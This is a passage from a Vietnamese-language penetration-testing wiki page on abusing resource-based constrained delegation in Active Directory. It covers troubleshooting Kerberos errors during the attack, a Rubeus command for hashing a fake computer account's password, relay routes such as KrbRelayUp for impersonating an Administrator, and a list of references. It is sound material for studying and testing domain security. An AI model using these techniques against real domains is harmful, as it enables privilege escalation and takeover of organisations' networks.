- **`KDC_ERR_ETYPE_NOSUPP`** trong quá trình **RBCD không có SPN**: các DC gần đây có thể từ chối đường đi **RC4-HMAC** bị ép buộc, vốn cần thiết cho thủ thuật `S4U2Self+U2U` + thay thế khóa phiên. Thay vào đó, hãy thử đường đi RBCD cổ điển **có SPN** với AES.<sup>[[10]](#references)[[15]](#references)</sup>
- **`KRB_AP_ERR_SKEW`**: Điều này có nghĩa là thời gian trên máy tính hiện tại khác với thời gian trên DC, khiến Kerberos hoạt động không đúng cách.
- **`preauth_failed`**: Điều này có nghĩa là tên người dùng và các hàm băm được cung cấp không dùng để đăng nhập được. Có thể bạn đã quên thêm "$" vào tên người dùng khi tạo các hàm băm (`.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local`)
- **`KDC_ERR_BADOPTION`** trong quá trình S4U2Proxy: Kiểm tra các hạn chế ủy quyền của tài khoản bị mạo danh, cờ forwardable của vé bằng chứng và xem KCD cổ điển hay bộ mô tả RBCD của mục tiêu có cho phép bước nhảy này không. Đây là **lỗi chính sách ủy quyền của KDC**, không phải phép thử xem dịch vụ đích có đang chạy hay người dùng có quyền truy cập ở cấp ứng dụng hay không. SPN đích chưa đăng ký thường sẽ gây ra lỗi **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** thay vào đó.<sup>[[21]](#references)[[22]](#references)</sup>

## <span class="translation-source-anchor" id="notes-relays-and-alternatives"></span>Ghi chú, chuyển tiếp và phương án thay thế

- Bạn cũng có thể ghi SD của RBCD qua Dịch vụ Web AD (ADWS) nếu LDAP bị lọc. Xem:


{{#ref}}
adws-enumeration.md
{{#endref}}

- Các chuỗi chuyển tiếp Kerberos thường kết thúc bằng RBCD để đạt được quyền SYSTEM cục bộ chỉ trong một bước. Xem các ví dụ thực tế từ đầu đến cuối:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

- Nếu tính năng ký LDAP/liên kết kênh được **tắt** và bạn có thể tạo tài khoản máy, các công cụ như **KrbRelayUp** có thể chuyển tiếp xác thực Kerberos bị ép buộc đến LDAP, đặt `msDS-AllowedToActOnBehalfOfOtherIdentity` cho tài khoản máy của bạn trên đối tượng máy tính đích, và ngay lập tức mạo danh **Quản trị viên** qua S4U từ một máy ngoài máy chủ.<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Lùa chó săn: Lạm dụng ủy quyền bị ràng buộc dựa trên tài nguyên để tấn công Active Directory](https://eladshamir.com/2019/01/28/Wagging-the-Dog.html)
- [2] [Thêm một góc nhìn về ủy quyền – harmj0y](https://blog.harmj0y.net/redteaming/another-word-on-delegation/)
- [3] [Ủy quyền bị ràng buộc dựa trên tài nguyên Kerberos: Chiếm quyền đối tượng máy tính](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/resource-based-constrained-delegation-ad-computer-object-take-over-and-privilged-code-execution#modifying-target-computers-ad-object)
- [4] [Netwrix – Lạm dụng ủy quyền bị ràng buộc dựa trên tài nguyên](https://netwrix.com/en/resources/blog/resource-based-constrained-delegation-abuse/)
- [5] [Kerberosity đã tiêu diệt miền: Tổng quan về Kerberos từ góc độ tấn công](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [6] [Impacket rbcd.py (chính thức)](https://github.com/fortra/impacket/blob/master/examples/rbcd.py)
- [7] [Bảng ghi nhớ Linux nhanh với cú pháp mới nhất](https://tldrbins.github.io/rbcd/)
- [8] [0xdf – HTB Bruno (tắt ký LDAP → chuyển tiếp Kerberos sang RBCD)](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [9] [Synacktiv - Khám phá RBCD giữa các miền và rừng](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd.html)
- [10] [Synacktiv - Khám phá RBCD giữa các miền và rừng: phần 2](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd-part-2.html)
- [11] [Nhánh Impacket của Synacktiv - cross_forest_rbcd](https://github.com/synacktiv/impacket/tree/cross_forest_rbcd)
- [12] [Microsoft Learn - Tổng quan về ủy quyền Kerberos có giới hạn](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [13] [Thông số mở của Microsoft - S4U2Self giữa các miền](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/f35b6902-6f5e-4cd0-be64-c50bbaaf54a5)
- [14] [Thông số mở của Microsoft - SamrChangePasswordUser](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-samr/9699d8ca-e1a4-433c-a8c3-d7bebeb01476)
- [15] [Microsoft Learn - Phát hiện và khắc phục việc sử dụng RC4 trong Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)
- [16] [Thông số mở của Microsoft – Chi tiết về S4U2Proxy](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/bde93b0e-f3c9-4ddf-9cd5-e9c237331c90)
- [17] [James Forshaw - Khai thác RBCD bằng tài khoản người dùng thông thường](https://www.tiraniddo.dev/2022/05/exploiting-rbcd-using-normal-user.html)
- [18] [Hunter Wade - Lạm dụng ủy quyền có giới hạn mà không cần chuyển đổi giao thức đối với tài khoản không có SPN](https://hunio.org/security/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts/)
- [19] [Sprocket Security - Lạm dụng ủy quyền có giới hạn mà không cần chuyển đổi giao thức đối với tài khoản không có SPN](https://www.sprocketsecurity.com/blog/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts)
- [20] [Impacket PR #2324 - S4U2Proxy với U2U](https://github.com/fortra/impacket/pull/2324)
- [21] [Microsoft MS-SFU - Sử dụng ServicesAllowedToSendForwardedTicketsTo](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/6d76bf10-3c48-4e14-9992-df1bd456455e)
- [22] [Microsoft Learn - Bật ghi nhật ký sự kiện Kerberos](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/enable-kerberos-event-logging)


{{#include ../../banners/hacktricks-training.md}}
